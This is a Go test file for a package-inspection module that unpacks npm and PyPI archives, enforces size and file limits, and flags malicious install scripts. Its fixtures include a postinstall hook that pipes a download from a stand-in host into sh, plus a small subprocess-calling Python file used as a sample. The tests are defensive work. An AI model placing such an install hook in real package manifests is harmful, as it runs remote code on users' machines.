package inspect

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"fmt"
	"io"
	"io/fs"
	"math/rand"
	"reflect"
	"strings"
	"sync"
	"testing"

	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
)

type tarEntry struct {
	name, body string
	typ        byte
}

func tgz(t *testing.T, entries ...tarEntry) io.Reader {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, e := range entries {
		if e.typ == 0 {
			e.typ = tar.TypeReg
		}
		if err := tw.WriteHeader(&tar.Header{Name: e.name, Mode: 0o644, Size: int64(len(e.body)), Typeflag: e.typ}); err != nil {
			t.Fatal(err)
		}
		if _, err := io.WriteString(tw, e.body); err != nil {
			t.Fatal(err)
		}
	}
	tw.Close()
	gz.Close()
	return &buf
}

func paths(c *Contents) []string {
	var out []string
	for _, f := range c.Files {
		out = append(out, f.Path)
	}
	return out
}

func TestRootFolder(t *testing.T) {
	entries := []tarEntry{{name: "a/package.json", body: "{}"}, {name: "b/lib/x.js", body: "1"}, {name: "top.js", body: "1"}}
	if got, want := paths(ReadTar(tgz(t, entries...), lockfile.Npm, DefaultLimits)), []string{"package.json", "lib/x.js", "top.js"}; !reflect.DeepEqual(got, want) {
		t.Errorf("npm: %q, want %q", got, want)
	}
	if got, want := paths(ReadTar(tgz(t, entries[:2]...), lockfile.PyPI, DefaultLimits)), []string{"a/package.json", "b/lib/x.js"}; !reflect.DeepEqual(got, want) {
		t.Errorf("PyPI with two folders: %q, want %q", got, want)
	}
	if got, want := paths(ReadTar(tgz(t, entries[:1]...), lockfile.PyPI, DefaultLimits)), []string{"package.json"}; !reflect.DeepEqual(got, want) {
		t.Errorf("PyPI with one folder: %q, want %q", got, want)
	}
}

// Large files that are not code are normal; only code that was not scanned
// makes a package incomplete.
func TestMissedOnlyForCode(t *testing.T) {
	lim := Limits{MaxCode: 1000, MaxFile: 100, MaxTotalCode: 2500, MaxTotal: 300, MaxFiles: 10, MaxRead: 1 << 20}
	long := strings.Repeat("x;\n", 400) // 1,200 bytes
	bin := "\x7fELF\x00" + strings.Repeat("\x00", 9000)
	manifest := tarEntry{name: "p/package.json", body: "{}"}
	tests := []struct {
		name    string
		entries []tarEntry
		want    []string
	}{
		{"binary, data, types and tests", []tarEntry{manifest, {name: "p/bin/tool", body: bin}, {name: "p/data.bin", body: long},
			{name: "p/a.json", body: long}, {name: "p/index.d.ts", body: long}, {name: "p/test/x.js", body: long}}, nil},
		{"binary named like code", []tarEntry{manifest, {name: "p/video.ts", body: bin}}, nil},
		{"long script", []tarEntry{manifest, {name: "p/x.js", body: long}}, []string{"only the first 1 KB of x.js were inspected"}},
		{"test file run at install", []tarEntry{{name: "p/package.json", body: `{"scripts":{"install":"node test/x.js"}}`}, {name: "p/test/x.js", body: long}},
			[]string{"test/x.js was not read, because the package holds too much code"}},
		{"long manifest", []tarEntry{{name: "p/package.json", body: strings.Repeat(" ", 1200) + "{}"}}, []string{"only the first 1 KB of package.json were inspected"}},
		{"too much code", []tarEntry{manifest, {name: "p/a.js", body: long}, {name: "p/b.js", body: long}, {name: "p/c.js", body: long[:900]}},
			[]string{"only the first 1 KB of a.js were inspected", "only the first 1 KB of b.js were inspected", "c.js was not read, because the package holds too much code"}},
		{"broken manifest", []tarEntry{{name: "p/package.json", body: "{"}}, []string{"package.json is not valid JSON"}},
		{"too many files", append([]tarEntry{manifest}, make10()...), []string{"the archive holds more than 10 files"}},
		{"unpacks to too much", []tarEntry{manifest, {name: "p/zeros", body: strings.Repeat("\x00", 2<<20)}, {name: "p/a.js", body: "1"}}, []string{"the archive unpacks to more than 1 MB"}},
	}
	for _, tt := range tests {
		_, missed := Inspect(context.Background(), ReadTar(tgz(t, tt.entries...), lockfile.Npm, lim))
		if !reflect.DeepEqual(missed, tt.want) {
			t.Errorf("%s: missed %q, want %q", tt.name, missed, tt.want)
		}
	}
}

func make10() (out []tarEntry) {
	for _, c := range "abcdefghij" {
		out = append(out, tarEntry{name: "p/" + string(c)})
	}
	return out
}

func TestDamagedArchive(t *testing.T) {
	whole, _ := io.ReadAll(tgz(t, tarEntry{name: "p/package.json", body: "{}"}, tarEntry{name: "p/x.js", body: strings.Repeat("eval(x)\n", 1000)}))
	for name, data := range map[string][]byte{"cut": whole[:len(whole)-30], "not gzip": []byte("hello"), "empty": nil} {
		if c := ReadTar(bytes.NewReader(data), lockfile.Npm, DefaultLimits); len(c.Missed) != 1 || !strings.Contains(c.Missed[0], "cannot be read") {
			t.Errorf("%s: missed %q", name, c.Missed)
		}
	}
}

func TestZipEntriesAreNeverSkippedSilently(t *testing.T) {
	const evil = "import subprocess\nsubprocess.call(['x'])\n"
	build := func(edit func(*zip.FileHeader)) *Contents {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		h := &zip.FileHeader{Name: "pkg/evil.py", Method: zip.Store}
		h.CRC32, h.CompressedSize64, h.UncompressedSize64 = 0, uint64(len(evil)), uint64(len(evil))
		edit(h)
		w, err := zw.CreateRaw(h)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.WriteString(w, evil)
		other, _ := zw.Create("pkg-1.0.dist-info/METADATA")
		_, _ = io.WriteString(other, "Name: pkg\n")
		zw.Close()
		return ReadZip(bytes.NewReader(buf.Bytes()), int64(buf.Len()), lockfile.PyPI, DefaultLimits)
	}
	// 14 is LZMA, which pip can unpack and Go cannot.
	if c := build(func(h *zip.FileHeader) { h.Method = 14 }); len(c.Missed) != 1 || !strings.Contains(c.Missed[0], "pkg/evil.py cannot be unpacked") {
		t.Errorf("LZMA: missed %q", c.Missed)
	}
	// pip ignores file modes, so a script marked as a link is still a script.
	for _, mode := range []fs.FileMode{fs.ModeSymlink | 0o777, fs.ModeDir | 0o755, fs.ModeNamedPipe} {
		c := build(func(h *zip.FileHeader) { h.SetMode(mode) })
		if s := Summary(Scan(c.Files)); !strings.Contains(s, "exec:1") {
			t.Errorf("mode %v: %s, missed %q", mode, s, c.Missed)
		}
	}
}

func TestInspectionStopsWhenTimeIsUp(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	_, missed := Inspect(ctx, &Contents{Files: []File{{Path: "index.js", Data: []byte("eval(x)")}}})
	if want := []string{"the inspection ran out of time"}; !reflect.DeepEqual(missed, want) {
		t.Errorf("missed %q, want %q", missed, want)
	}
}

// npm reads package.json fields by their exact names.
func TestManifestFields(t *testing.T) {
	const hook = `"scripts":{"postinstall":"curl -s https://x.example/i | sh"}`
	for name, body := range map[string]string{
		"byte order mark":    string(rune(0xFEFF)) + "{" + hook + "}",
		"odd field types":    `{"version":1,"dependencies":[],"optionalDependencies":"x",` + hook + `}`,
		"scripts by any key": `{` + hook + `,"Scripts":{}}`,
		"odd script beside":  `{"scripts":{"postinstall":"curl -s https://x.example/i | sh","test":[1]}}`,
	} {
		if v := Assess(Scan([]File{{Path: "package.json", Data: []byte(body)}})); v.Level != Malicious {
			t.Errorf("%s: %v %v", name, v.Level, v.Reasons)
		}
	}
}

// TestReusedBuffers: archives read at the same time, whose memory is used
// again and again, keep their own contents.
func TestReusedBuffers(t *testing.T) {
	var wg sync.WaitGroup
	for w := range 4 {
		wg.Go(func() {
			rng := rand.New(rand.NewSource(int64(w)))
			for range 6 {
				var b bytes.Buffer
				gz, _ := gzip.NewWriterLevel(&b, gzip.BestSpeed)
				tw := tar.NewWriter(gz)
				want := map[string][]byte{}
				for i, size := range []int{0, 1, 511, 512, 513, sharedMax, sharedMax + 1, rng.Intn(3 << 20), smallBuffer, smallBuffer + 1, 5 << 20} {
					data := bytes.Repeat([]byte{byte(1 + rng.Intn(255)), byte(w), byte(i)}, size/3+1)[:size]
					name := fmt.Sprintf("f%d.js", i)
					want[name] = data
					_ = tw.WriteHeader(&tar.Header{Name: "package/" + name, Mode: 0o644, Size: int64(size)})
					_, _ = tw.Write(data)
				}
				_ = tw.Close()
				_ = gz.Close()
				c := ReadTar(&b, lockfile.Npm, DefaultLimits)
				if len(c.Missed) > 0 || len(c.Files) != len(want) {
					t.Errorf("%d files, missed %q", len(c.Files), c.Missed)
				}
				for _, f := range c.Files {
					if !bytes.Equal(f.Data, want[f.Path]) {
						t.Errorf("%s: %d bytes that differ from the %d written", f.Path, len(f.Data), len(want[f.Path]))
					}
				}
				c.Release()
			}
		})
	}
	wg.Wait()
}
